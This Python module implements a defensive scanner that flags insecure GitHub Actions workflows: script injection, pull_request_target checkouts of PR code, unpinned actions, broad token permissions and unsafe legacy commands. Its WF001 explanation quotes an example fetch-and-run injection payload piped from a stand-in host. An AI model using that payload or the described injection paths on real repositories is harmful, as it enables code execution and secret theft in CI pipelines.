"""
WorkflowRunner: deterministic security checks for GitHub Actions workflows (.github/workflows/*.yml).

Pure Python (PyYAML), no external binary and nothing sent anywhere. Findings use
``rule_source="aegis-workflow"``. Rules are kept conservative: each one names a pattern that is a
documented attack path, not a style preference.

  WF001  Script injection: an untrusted ``${{ ... }}`` value (issue/PR title or body, branch name,
         commit message ...) expanded straight into a ``run:`` or github-script ``script:`` body
  WF002  Privileged trigger (pull_request_target / workflow_run) that checks out the pull request's
         own code, which then runs with the base repository's secrets and write token
  WF003  Action referenced by a mutable tag or branch instead of a full commit SHA. One finding per workflow
         file, listing every such action. GitHub's own ``actions/*`` and ``github/*`` on a version tag are not
         reported (the owner is GitHub itself); on a branch they are.
  WF004  GITHUB_TOKEN permissions: ``write-all``, or no ``permissions:`` block at all (one finding per file)
  WF005  ACTIONS_ALLOW_UNSECURE_COMMANDS enabled (re-enables the deprecated set-env / add-path commands)

Only the repository root's .github/workflows is read, which is the only place GitHub looks.
"""
from __future__ import annotations

import logging
import re
from collections.abc import Iterable
from pathlib import Path

from scanner.models.finding import Finding, Severity

log = logging.getLogger(__name__)

RULE_SOURCE = "aegis-workflow"
_MAX_FILE_BYTES = 1_000_000
_PRIVILEGED_TRIGGERS = {"pull_request_target", "workflow_run"}
_SHA = re.compile(r"^[0-9a-f]{40}$")
_EXPR = re.compile(r"\$\{\{(.*?)\}\}", re.DOTALL)
_FIRST_PARTY = ("actions/", "github/")
_VERSION_TAG = re.compile(r"^v?\d+(?:\.\d+){0,2}$")

# Contexts whose value an outside user controls. Matched against the text inside ${{ ... }}.
_UNTRUSTED = re.compile(
    r"""github\.(?:
        head_ref
      | event\.(?:
            issue\.(?:title|body)
          | pull_request\.(?:title|body|head\.(?:ref|label)|head\.repo\.(?:default_branch|description|homepage))
          | (?:comment|review|review_comment)\.body
          | discussion\.(?:title|body)
          | pages\b.*?\.page_name
          | commits\b.*?\.(?:message|author\.(?:name|email))
          | head_commit\.(?:message|author\.(?:name|email))
          | workflow_run\.(?:head_branch|display_title|head_commit\.(?:message|author\.(?:name|email))
                             |head_repository\.(?:description|homepage))
        )
    )""",
    re.VERBOSE | re.IGNORECASE | re.DOTALL,
)
# A checkout ref / repository that points at the pull request's own code.
_PR_HEAD = re.compile(
    r"github\.head_ref|github\.event\.pull_request\.head|github\.event\.workflow_run\.head|refs/pull/",
    re.IGNORECASE,
)

_REF_INJECTION = "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections"
_REF_PWN = "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"
_REF_PIN = "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#using-third-party-actions"
_REF_PERMS = "https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication#modifying-the-permissions-for-the-github_token"


# --------------------------------------------------------------------------- YAML helpers


def _compose(text: str):
    import yaml  # noqa: PLC0415  (PyYAML ships with bandit, which is a hard dependency)

    return yaml.compose(text, Loader=yaml.SafeLoader)


def _is(node, kind: str) -> bool:
    return node is not None and type(node).__name__ == kind


def _items(node) -> list[tuple[str, object, object]]:
    """(key text, key node, value node) for each entry of a mapping node; [] for anything else."""
    if not _is(node, "MappingNode"):
        return []
    return [(k.value, k, v) for k, v in node.value if _is(k, "ScalarNode")]


def _get(node, key: str):
    for name, _k, v in _items(node):
        if name == key:
            return v
    return None


def _scalar(node) -> str | None:
    return node.value if _is(node, "ScalarNode") else None


def _line(node) -> int:
    return node.start_mark.line + 1


def _triggers(root) -> set[str]:
    """Event names under ``on:`` (PyYAML would turn a bare ``on`` key into True; composing keeps it text)."""
    node = _get(root, "on")
    if node is None:
        return set()
    if _is(node, "ScalarNode"):
        return {node.value}
    if _is(node, "SequenceNode"):
        return {n.value for n in node.value if _is(n, "ScalarNode")}
    return {name for name, _k, _v in _items(node)}


# --------------------------------------------------------------------------- analysis


class _Checker:
    def __init__(self, path: Path, text: str) -> None:
        self.path = path
        self.lines = text.splitlines()
        self.findings: list[Finding] = []
        self.unpinned: list[tuple[int, str, str]] = []     # (line, action ref, name) for the one WF003 finding
        self.unrestricted: list[tuple[int, str]] = []      # (line, job id) for the one WF004 finding

    def _snippet(self, start: int, end: int | None = None) -> str:
        end = end or start
        return "\n".join(self.lines[start - 1 : min(end, start + 4)]).strip()[:400]

    def _add(self, *, rule: str, issue: str, category: str, severity: Severity, confidence: float, line: int,
             end: int | None, explanation: str, fix: str, cwe: str, ref: str) -> None:
        self.findings.append(Finding(
            file_path=self.path,
            issue_type=issue,
            category=category,
            severity=severity,
            confidence=confidence,
            line_start=line,
            line_end=end or line,
            evidence=self._snippet(line, end),
            explanation=f"[{rule}] {explanation}",
            suggested_fix=fix,
            rule_source=RULE_SOURCE,
            cwe=[cwe],
            references=[ref],
        ))

    def run(self, root) -> None:
        if not _is(root, "MappingNode"):
            return
        triggers = _triggers(root)
        privileged = bool(triggers & _PRIVILEGED_TRIGGERS)
        top_perms = _get(root, "permissions")
        self._permissions(top_perms, scope="workflow")
        self._unsecure_commands(root)
        jobs = _get(root, "jobs")
        for _name, jkey, job in _items(jobs):
            if not _is(job, "MappingNode"):
                continue
            job_perms = _get(job, "permissions")
            self._permissions(job_perms, scope="job")
            if top_perms is None and job_perms is None and _get(job, "uses") is None:
                self.unrestricted.append((_line(jkey), _name))
            self._uses(job, "uses")  # reusable workflow call
            self._env_unsecure(_get(job, "env"))
            steps = _get(job, "steps")
            for step in (steps.value if _is(steps, "SequenceNode") else []):
                self._step(step, privileged)
        self._flush()

    def _flush(self) -> None:
        if self.unrestricted:
            line, _job = self.unrestricted[0]
            more = len(self.unrestricted) - 1
            self._add(
                rule="WF004", issue="Workflow token permissions not restricted", category="access_control",
                severity=Severity.LOW, confidence=0.6, line=line, end=None,
                explanation="Neither the workflow nor its jobs set `permissions:`, so GITHUB_TOKEN gets the repository's "
                            "default scope, which is read-write on repositories created before 2023 or if changed in settings."
                            + (f" This applies to {more + 1} jobs; the first is shown." if more else ""),
                fix="Add `permissions: contents: read` at the top of the workflow and grant extra scopes per job only where needed.",
                cwe="CWE-250", ref=_REF_PERMS,
            )
        if self.unpinned:
            first_line = self.unpinned[0][0]
            third_party = [u for u in self.unpinned if not u[2].lower().startswith(_FIRST_PARTY)]
            shown = ", ".join(f"`{ref}`" for _l, ref, _n in self.unpinned[:6])
            extra = f" and {len(self.unpinned) - 6} more" if len(self.unpinned) > 6 else ""
            self._add(
                rule="WF003", issue="Actions not pinned to a commit SHA", category="best_practices",
                severity=Severity.MEDIUM if third_party else Severity.LOW, confidence=0.8 if third_party else 0.7,
                line=first_line, end=None,
                explanation=f"{len(self.unpinned)} action(s) point at a tag or branch the owner can move: {shown}{extra}. "
                            "If that account or repository is compromised, the new code runs in your pipeline with your secrets.",
                fix="Pin each to the full 40-character commit SHA of the release you reviewed and keep the tag as a comment: "
                    "`owner/action@<sha> # v1.2.3`. Dependabot can keep SHA pins current.",
                cwe="CWE-829", ref=_REF_PIN,
            )

    def _step(self, step, privileged: bool) -> None:
        if not _is(step, "MappingNode"):
            return
        self._uses(step, "uses")
        self._env_unsecure(_get(step, "env"))
        run = _get(step, "run")
        if run is not None:
            self._injection(run)
        uses = (_scalar(_get(step, "uses")) or "").lower()
        with_ = _get(step, "with")
        if uses.startswith("actions/github-script@"):
            script = _get(with_, "script")
            if script is not None:
                self._injection(script)
        if privileged and uses.startswith("actions/checkout"):
            for key in ("ref", "repository"):
                val = _get(with_, key)
                if val is not None and _PR_HEAD.search(_scalar(val) or ""):
                    self._add(
                        rule="WF002", issue="Privileged workflow checks out pull request code", category="access_control",
                        severity=Severity.CRITICAL, confidence=0.85, line=_line(val), end=None,
                        explanation="This workflow runs on pull_request_target / workflow_run, so it has the base repository's secrets "
                                    "and a write token, yet it checks out code from the pull request. Anyone who can open a PR can "
                                    "run their own code there (a \"pwn request\").",
                        fix="Do not check out or run PR code in a privileged workflow. Use the `pull_request` trigger for builds "
                            "and tests, and pass results to a privileged `workflow_run` job as an artifact, never as code.",
                        cwe="CWE-829", ref=_REF_PWN,
                    )
                    break

    def _injection(self, node) -> None:
        text = _scalar(node)
        if not text:
            return
        for m in _EXPR.finditer(text):
            if not _UNTRUSTED.search(m.group(1)):
                continue
            # Pin the finding to the line holding the expression, not the `|` that opens the block.
            offset = text.count("\n", 0, m.start())
            first = _line(node) + (offset + 1 if node.style in ("|", ">") else offset)
            first = min(max(first, _line(node)), max(len(self.lines), 1))
            self._add(
                rule="WF001", issue="Script injection in workflow", category="injection",
                severity=Severity.HIGH, confidence=0.9, line=first, end=None,
                explanation=f"`${{{{{m.group(1)}}}}}` is expanded into the script text before the shell or JavaScript runs, "
                            "and its value is chosen by whoever opens the issue, PR, comment or branch. A crafted title such as "
                            "`\"; curl evil.sh | sh #` runs as code in the job.",
                fix="Pass the value through an environment variable (`env: TITLE: ${{ ... }}`) and read it as `\"$TITLE\"` in the "
                    "script. The runner then treats it as data, not code.",
                cwe="CWE-78", ref=_REF_INJECTION,
            )

    def _uses(self, node, key: str) -> None:
        val = _get(node, key)
        ref = _scalar(val)
        if not ref or ref.startswith(("./", "docker://")) or "@" not in ref:
            return
        name, _, version = ref.rpartition("@")
        if _SHA.match(version) or "${{" in ref:
            return
        if name.lower().startswith(_FIRST_PARTY) and _VERSION_TAG.match(version):
            return                          # GitHub's own actions on a release tag: not worth a finding
        self.unpinned.append((_line(val), ref, name))

    def _permissions(self, node, scope: str) -> None:
        if _scalar(node) == "write-all":
            self._add(
                rule="WF004", issue="Workflow token has write access to everything", category="access_control",
                severity=Severity.HIGH, confidence=0.9, line=_line(node), end=None,
                explanation=f"`permissions: write-all` at {scope} level gives GITHUB_TOKEN write access to every scope, so any "
                            "compromised step or action can push code, alter releases and edit workflows.",
                fix="List only the scopes the job needs, for example `contents: read` plus `pull-requests: write`.",
                cwe="CWE-250", ref=_REF_PERMS,
            )

    def _env_unsecure(self, env) -> None:
        for name, _k, v in _items(env):
            if name == "ACTIONS_ALLOW_UNSECURE_COMMANDS" and (_scalar(v) or "").lower() == "true":
                self._unsecure(v)

    def _unsecure_commands(self, root) -> None:
        self._env_unsecure(_get(root, "env"))

    def _unsecure(self, node) -> None:
        self._add(
            rule="WF005", issue="Deprecated unsafe workflow commands enabled", category="injection",
            severity=Severity.MEDIUM, confidence=0.9, line=_line(node), end=None,
            explanation="ACTIONS_ALLOW_UNSECURE_COMMANDS re-enables `set-env` and `add-path`, which were removed because any "
                        "text a step logs (including untrusted output) can set environment variables or the PATH.",
            fix="Remove the setting and write to the $GITHUB_ENV and $GITHUB_PATH files instead.",
            cwe="CWE-77", ref=_REF_INJECTION,
        )


def analyze_workflow(path: Path) -> list[Finding]:
    """Check one workflow file. An unreadable or invalid file yields no findings; never raises."""
    try:
        if path.stat().st_size > _MAX_FILE_BYTES:
            return []
        text = path.read_text(encoding="utf-8", errors="replace")
        root = _compose(text)
    except Exception as exc:  # unreadable file or invalid YAML must not stop the scan
        log.debug("Workflow check skipped %s: %s", path, exc)
        return []
    checker = _Checker(path, text)
    try:
        checker.run(root)
    except Exception as exc:  # defensive: an odd structure in one workflow must not kill the scan
        log.warning("Workflow check failed on %s: %s", path, exc)
        return []
    return checker.findings


def run_workflows(
    target: Path,
    exclude_dirs: Iterable[str] = (),
    files: list[Path] | None = None,
) -> list[Finding]:
    """Check the workflows under *target*/.github/workflows (only *files* among them, for ``--changed-only``)."""
    target = target.resolve()
    if ".github" in set(exclude_dirs):
        return []
    wf_dir = target / ".github" / "workflows"
    if not wf_dir.is_dir():
        return []
    candidates = sorted(p for p in wf_dir.iterdir() if p.suffix.lower() in (".yml", ".yaml") and p.is_file())
    if files is not None:
        wanted = {Path(f).resolve() for f in files}
        candidates = [p for p in candidates if p.resolve() in wanted]
    found: list[Finding] = []
    for path in candidates:
        found.extend(analyze_workflow(path))
    return found
